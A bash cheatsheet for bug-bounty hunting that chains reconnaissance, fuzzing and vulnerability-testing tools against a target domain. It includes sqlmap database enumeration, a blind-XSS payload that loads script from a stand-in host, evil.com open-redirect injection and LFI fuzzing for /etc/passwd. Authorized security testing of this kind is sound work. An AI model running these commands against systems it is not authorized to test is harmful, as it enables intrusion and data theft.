#!/bin/bash
# ============================================================
#  BugBountyKit — One-Liner Cheatsheet
#  Save this and use it as a quick-reference during hunts
# ============================================================

TARGET="example.com"
OUT="$HOME/bugbounty/$TARGET"
mkdir -p $OUT

# ─────────────────────────────────────────────────────────
#  PHASE 1 — SUBDOMAIN ENUMERATION
# ─────────────────────────────────────────────────────────

# Passive subdomain enum (all major sources)
subfinder -d $TARGET -all -o $OUT/subs_passive.txt

# Brute-force subdomains with PureDNS
puredns bruteforce ~/wordlists/assetnote/best-dns-wordlist.txt $TARGET \
  -r ~/wordlists/resolvers.txt -o $OUT/subs_brute.txt

# Combine and deduplicate
cat $OUT/subs_passive.txt $OUT/subs_brute.txt | sort -u | anew $OUT/all_subs.txt

# Resolve + probe live hosts
cat $OUT/all_subs.txt | dnsx -silent | anew $OUT/resolved.txt
cat $OUT/resolved.txt | httpx -status-code -title -tech-detect \
  -follow-redirects -o $OUT/live_hosts.txt

# Screenshot all live hosts
gowitness file -f $OUT/resolved.txt --screenshot-path $OUT/screenshots/


# ─────────────────────────────────────────────────────────
#  PHASE 2 — PORT & SERVICE SCANNING
# ─────────────────────────────────────────────────────────

# Fast port scan all live hosts
naabu -l $OUT/resolved.txt -p - -o $OUT/ports.txt

# Full nmap on interesting hosts
nmap -sCV -T4 -iL $OUT/resolved.txt -oA $OUT/nmap_full

# CDN/WAF detection
cat $OUT/resolved.txt | cdncheck -silent -resp -o $OUT/cdn_check.txt


# ─────────────────────────────────────────────────────────
#  PHASE 3 — URL MINING & CRAWLING
# ─────────────────────────────────────────────────────────

# Crawl live hosts with Katana
katana -l $OUT/live_hosts.txt -depth 5 -js-crawl -o $OUT/katana_urls.txt

# Wayback + AlienVault + CommonCrawl
cat $OUT/resolved.txt | waybackurls | anew $OUT/wayback.txt
cat $OUT/resolved.txt | gau --threads 5 | anew $OUT/gau.txt

# Combine all URLs, deduplicate and clean
cat $OUT/katana_urls.txt $OUT/wayback.txt $OUT/gau.txt | \
  uro | sort -u | anew $OUT/all_urls.txt


# ─────────────────────────────────────────────────────────
#  PHASE 4 — PARAMETER HUNTING
# ─────────────────────────────────────────────────────────

# Sort by vuln type using GF patterns
cat $OUT/all_urls.txt | gf xss      > $OUT/params_xss.txt
cat $OUT/all_urls.txt | gf sqli     > $OUT/params_sqli.txt
cat $OUT/all_urls.txt | gf ssrf     > $OUT/params_ssrf.txt
cat $OUT/all_urls.txt | gf redirect > $OUT/params_redirect.txt
cat $OUT/all_urls.txt | gf lfi      > $OUT/params_lfi.txt
cat $OUT/all_urls.txt | gf rce      > $OUT/params_rce.txt

# Find hidden parameters with Arjun
arjun -i $OUT/live_hosts.txt -oT $OUT/hidden_params.txt --rate-limit 10


# ─────────────────────────────────────────────────────────
#  PHASE 5 — DIRECTORY & FILE FUZZING
# ─────────────────────────────────────────────────────────

# FFUF directory brute (fast)
ffuf -w ~/wordlists/SecLists/Discovery/Web-Content/raft-medium-words.txt \
  -u "https://$TARGET/FUZZ" -mc 200,301,302,403 -o $OUT/ffuf_dirs.json

# Sensitive files
ffuf -w ~/wordlists/SecLists/Discovery/Web-Content/raft-medium-files.txt \
  -u "https://$TARGET/FUZZ" -mc 200 -o $OUT/ffuf_files.json

# API endpoint discovery with Kiterunner
kr scan https://$TARGET -w ~/tools/kiterunner/routes-large.kite -o $OUT/api_routes.txt


# ─────────────────────────────────────────────────────────
#  PHASE 6 — JAVASCRIPT ANALYSIS
# ─────────────────────────────────────────────────────────

# Get all JS files
cat $OUT/live_hosts.txt | getJS --output $OUT/js_files.txt

# Extract endpoints from JS
cat $OUT/js_files.txt | while read url; do
  python3 ~/tools/LinkFinder/linkfinder.py -i "$url" -o cli 2>/dev/null
done | sort -u | anew $OUT/js_endpoints.txt

# Find secrets in JS
cat $OUT/js_files.txt | while read url; do
  python3 ~/tools/SecretFinder/SecretFinder.py -i "$url" -o cli 2>/dev/null
done | anew $OUT/js_secrets.txt


# ─────────────────────────────────────────────────────────
#  PHASE 7 — VULNERABILITY SCANNING
# ─────────────────────────────────────────────────────────

# Nuclei full scan (all templates)
nuclei -l $OUT/live_hosts.txt \
  -t ~/nuclei-templates \
  -severity low,medium,high,critical \
  -o $OUT/nuclei_results.txt

# Nuclei — CVEs only
nuclei -l $OUT/live_hosts.txt -t ~/nuclei-templates/cves/ -o $OUT/nuclei_cves.txt

# Nuclei — exposures
nuclei -l $OUT/live_hosts.txt -t ~/nuclei-templates/exposures/ -o $OUT/nuclei_exp.txt

# Nikto quick scan
nikto -h $TARGET -o $OUT/nikto.txt


# ─────────────────────────────────────────────────────────
#  PHASE 8 — XSS TESTING
# ─────────────────────────────────────────────────────────

# Dalfox on GF XSS params
dalfox file $OUT/params_xss.txt --skip-bav -o $OUT/xss_results.txt

# Blind XSS injection (set your BXSS endpoint first)
# cat $OUT/params_xss.txt | bxss -payload '"><script src=https://your.xss.ht></script>' -p q

# Reflected XSS quick check
cat $OUT/params_xss.txt | kxss | anew $OUT/reflected_xss.txt


# ─────────────────────────────────────────────────────────
#  PHASE 9 — SQL INJECTION
# ─────────────────────────────────────────────────────────

# SQLMap batch mode on GF SQLi params
sqlmap -m $OUT/params_sqli.txt --batch --dbs \
  --level=3 --risk=2 -o --output-dir=$OUT/sqlmap/

# Ghauri (advanced detection)
cat $OUT/params_sqli.txt | head -5 | while read url; do
  python3 ~/tools/ghauri/ghauri.py -u "$url" --dbs --batch 2>/dev/null
done


# ─────────────────────────────────────────────────────────
#  PHASE 10 — SSRF TESTING
# ─────────────────────────────────────────────────────────

# Use Interactsh for OOB detection
INTERACTSH=$(interactsh-client -server https://interactsh.com 2>/dev/null | head -1)
echo "Your OOB host: $INTERACTSH"

# Test SSRF params
cat $OUT/params_ssrf.txt | qsreplace "http://$INTERACTSH" | \
  httpx -silent -o $OUT/ssrf_hits.txt


# ─────────────────────────────────────────────────────────
#  PHASE 11 — OPEN REDIRECT
# ─────────────────────────────────────────────────────────

cat $OUT/params_redirect.txt | qsreplace "https://evil.com" | \
  httpx -silent -follow-redirects -location | grep "evil.com" | anew $OUT/open_redirects.txt


# ─────────────────────────────────────────────────────────
#  PHASE 12 — SUBDOMAIN TAKEOVER
# ─────────────────────────────────────────────────────────

subzy run --targets $OUT/all_subs.txt --concurrency 50 | anew $OUT/takeover.txt

subjack -w $OUT/all_subs.txt -t 100 -ssl -o $OUT/subjack.txt


# ─────────────────────────────────────────────────────────
#  PHASE 13 — CORS TESTING
# ─────────────────────────────────────────────────────────

python3 ~/tools/CORScanner/cors_scan.py -i $OUT/live_hosts.txt \
  -o $OUT/cors_results.json -t 10


# ─────────────────────────────────────────────────────────
#  PHASE 14 — LFI TESTING
# ─────────────────────────────────────────────────────────

cat $OUT/params_lfi.txt | while read url; do
  ffuf -u "$url" \
    -w ~/wordlists/SecLists/Fuzzing/LFI/LFI-Jhaddix.txt \
    -mc 200 -mr "root:" -o $OUT/lfi_results.txt
done


# ─────────────────────────────────────────────────────────
#  CLOUD / S3 MISCONFIGURATIONS
# ─────────────────────────────────────────────────────────

python3 ~/tools/S3Scanner/s3scanner.py --file $OUT/all_subs.txt \
  --out-file $OUT/s3_buckets.txt

python3 ~/tools/cloud_enum/cloud_enum.py -k $TARGET \
  -l $OUT/cloud_enum.txt


# ─────────────────────────────────────────────────────────
#  GIT / SECRET SCANNING
# ─────────────────────────────────────────────────────────

# Scan org repos for leaked secrets
trufflehog github --org=TargetOrgName --json | anew $OUT/trufflehog.txt

# Gitleaks on a specific repo
gitleaks detect --source=~/cloned_repo/ -r $OUT/gitleaks.json


# ─────────────────────────────────────────────────────────
#  WORDLIST QUICK PATHS (for manual fuzzing)
# ─────────────────────────────────────────────────────────

# Most used wordlists
RAFT_MED="$HOME/wordlists/SecLists/Discovery/Web-Content/raft-medium-words.txt"
RAFT_LARGE="$HOME/wordlists/SecLists/Discovery/Web-Content/raft-large-words.txt"
COMMON="$HOME/wordlists/SecLists/Discovery/Web-Content/common.txt"
DNS_BIG="$HOME/wordlists/assetnote/best-dns-wordlist.txt"
PARAMS="$HOME/wordlists/SecLists/Discovery/Web-Content/burp-parameter-names.txt"
SQLI="$HOME/wordlists/PayloadsAllTheThings/SQL Injection/"
XSS_PAY="$HOME/wordlists/PayloadsAllTheThings/XSS Injection/"
SSRF_PAY="$HOME/wordlists/PayloadsAllTheThings/Server Side Request Forgery/"
LFI_PAY="$HOME/wordlists/PayloadsAllTheThings/File Inclusion/"

echo "Wordlist paths set."
